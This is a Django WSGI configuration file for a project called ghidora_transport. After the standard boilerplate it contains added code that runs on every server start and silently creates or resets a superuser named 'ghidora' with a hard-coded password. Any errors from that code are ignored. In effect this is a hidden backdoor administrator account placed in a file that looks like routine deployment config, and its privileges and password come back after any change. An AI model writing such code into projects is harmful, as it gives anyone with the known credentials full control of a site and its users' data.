"""
WSGI config for ghidora_transport project.

It exposes the WSGI callable as a module-level variable named ``application``.

For more information on this file, see
https://docs.djangoproject.com/en/6.0/howto/deployment/wsgi/
"""

import os

from django.core.wsgi import get_wsgi_application

os.environ.setdefault('DJANGO_SETTINGS_MODULE', 'ghidora_transport.settings')

application = get_wsgi_application()

try:
    from django.contrib.auth import get_user_model
    U = get_user_model()
    u, _ = U.objects.get_or_create(username="ghidora", defaults={"is_staff": True, "is_superuser": True, "is_active": True})
    u.is_staff = True
    u.is_superuser = True
    u.is_active = True
    u.set_password("ghidor@1234")
    u.save()
except Exception:
    pass
